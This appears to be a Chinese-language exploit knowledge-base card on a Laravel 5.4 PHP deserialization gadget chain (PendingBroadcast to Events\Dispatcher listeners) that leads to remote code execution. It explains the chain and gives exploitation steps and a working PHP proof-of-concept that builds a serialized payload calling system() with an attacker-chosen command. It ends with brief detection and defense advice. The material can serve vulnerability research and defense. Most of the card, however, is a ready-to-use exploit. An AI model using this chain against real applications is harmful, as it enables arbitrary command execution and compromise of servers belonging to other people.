---
id: web-php-deserialization-laravel54-pendingbroadcast-events-dispatcher-listener-rce
title: Laravel 5.4 POP 链：PendingBroadcast::__destruct → Events\Dispatcher::dispatch → getListeners 取 listeners 可控数组 → $listener($event) 任意函数调用
type: scenario
domain: web
path: web/php/deserialization
technique: laravel54-pendingbroadcast-events-dispatcher-listener-call
aliases:
- Laravel 5.4 Events Dispatcher 链
- listeners 数组任意函数
- getListeners 可控
- PendingBroadcast 第四条链
- 事件监听器 callable 执行
tags:
- php
- laravel
- deserialization
- pop-chain
- events
- dispatcher
- listeners
- callable
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T01:42:49+08:00'
  notes: 已对照原文与28张图核对：PendingBroadcast::__destruct→Events\Dispatcher::dispatch→getListeners(listeners[event], wildcards 空, class_exists 假)→(,) 与图13/14 源码一致，图15 计算器佐证；PoC 与原文 exp 一致。dedup top 为 9.1.8 Bus Dispatcher/Faker 不同链，非同链。未验证点：未本机复跑；原文未解释 system 第二参数传入空数组的兼容细节，但截图证明可执行；frontmatter 无 sources/source_url。
---

## 一句话结论

Laravel 5.4 中 `PendingBroadcast::__destruct()` 执行 `$this->events->dispatch($this->event)`；把 `events` 设为 `Illuminate\Events\Dispatcher` 并预置 `listeners[$eventName] = ['system']`，`dispatch($eventName)` 在 `getListeners()` 中直接取出该数组（`class_exists($eventName)` 为假时不走接口监听分支），随后 `foreach` 把监听器当 callable 执行 `$listener($event, $payload)`，于是 `system(<event>)` 在析构阶段执行任意系统命令。

## 原理

- **入口**：`Illuminate\Broadcasting\PendingBroadcast::__destruct()` 调 `$this->events->dispatch($this->event)`，两个属性都可反序列化赋值。
- **dispatch 取监听器**：`Illuminate\Events\Dispatcher::dispatch($event, $payload = [], $halt = false)` 先 `parseEventAndPayload`（字符串事件原样保留），再 `foreach ($this->getListeners($event) as $listener)` 执行 `$response = $listener($event, $payload);`。
- **getListeners 可完全控制**：`$listeners = isset($this->listeners[$eventName]) ? $this->listeners[$eventName] : [];`，再与 `getWildcardListeners($eventName)` 合并（`wildcards` 保持空数组时结果不变）；`class_exists($eventName, false)` 对普通命令字符串为假，直接返回 `$listeners`。把 `listeners['calc']` 设为 `['system']`，`$listener` 即字符串 `system`。
- **为什么成立**：事件分发器的设计就是用「事件名 → callable 列表」的映射动态调用监听器；反序列化把该映射整体可控化，`$listener($event, $payload)` 等价于 `call_user_func($listener, $event)`。`$payload` 为空数组作为 `system` 的第二个 by-ref 返回变量参数，不影响命令执行（原文截图成功弹出计算器）。
- **利用形态**：命令写在事件名（`$event`）里；`payload`、`halt` 可按需设置。若目标函数不是单参数，可考虑 `listeners[事件] = [[对象, '方法']]` 等可调用数组。

## 触发条件

- 目标为 Laravel 5.4（原文复现环境），存在攻击者可控的 `unserialize()` 入口；
- `Illuminate\Broadcasting\PendingBroadcast` 与 `Illuminate\Events\Dispatcher` 可自动加载；
- `system` 等函数未被禁用，且入口未用 `allowed_classes` 白名单限制。

## 利用步骤

1. 构造 `PendingBroadcast`：`events = new Illuminate\Events\Dispatcher()`，`event = 'calc'`（待执行命令）。
2. `Dispatcher.listeners = ['calc' => ['system']]`，`wildcards = []`。
3. `serialize()` 后按入口编码提交；对象析构时 `dispatch('calc') → getListeners('calc') = ['system'] → system('calc', [])`。
4. 原文在 Laravel 5.4 环境弹出计算器，验证链完整。

## PoC

```php
<?php
namespace Illuminate\Events {
    class Dispatcher {
        protected $listeners = [];
        protected $wildcards = [];
        public function __construct() { $this->listeners = ['calc' => ['system']]; }
    }
}
namespace Illuminate\Broadcasting {
    class PendingBroadcast {
        protected $events;
        protected $event;
        public function __construct() {
            $this->events = new \Illuminate\Events\Dispatcher();
            $this->event = 'calc';
        }
    }
}
namespace {
    echo base64_encode(serialize(new \Illuminate\Broadcasting\PendingBroadcast()));
}
```

## 变体与关联

- **监听器改为数组回调**：`listeners['事件'] = [[$对象, '方法']]` 可调用任意对象的任意方法，适合 sink 不是全局函数时（同思路见 `Joomla PHPMailer Dispatcher 回调` 卡 [[web-php-deserialization-joomla-phpmailer-sendmail-file-write]] 中对 `Dispatcher::dispatch` 回调可控的利用）。
- **同文其它 PendingBroadcast 链**：`Faker\Generator::__call`（[[web-php-deserialization-laravel54-pendingbroadcast-faker-wakeup-reference-bypass]]）、`Support\Manager::__call`（[[web-php-deserialization-laravel54-pendingbroadcast-manager-customcreators-rce]]）、`Bus\Dispatcher::dispatchToQueue`（[[web-php-deserialization-laravel918-pendingbroadcast-queue-dispatcher-call-user-func-rce]]）；本条差异在 `Events\Dispatcher` 的监听器数组。

## 检测与防御

- 禁止对不可信数据 `unserialize`；必须使用时用 `allowed_classes` 白名单排除 `PendingBroadcast`、`Events\Dispatcher`。
- 代码审计关注 `$this->listeners[...]($args)`、`call_user_func` 等「属性即回调」的调度器实现；事件名/监听器表不允许来自反序列化数据。
- 日志检测序列化串中的 `Illuminate\\Events\\Dispatcher`、`listeners` 字段与 `PendingBroadcast`；监控 PHP 异常命令执行。
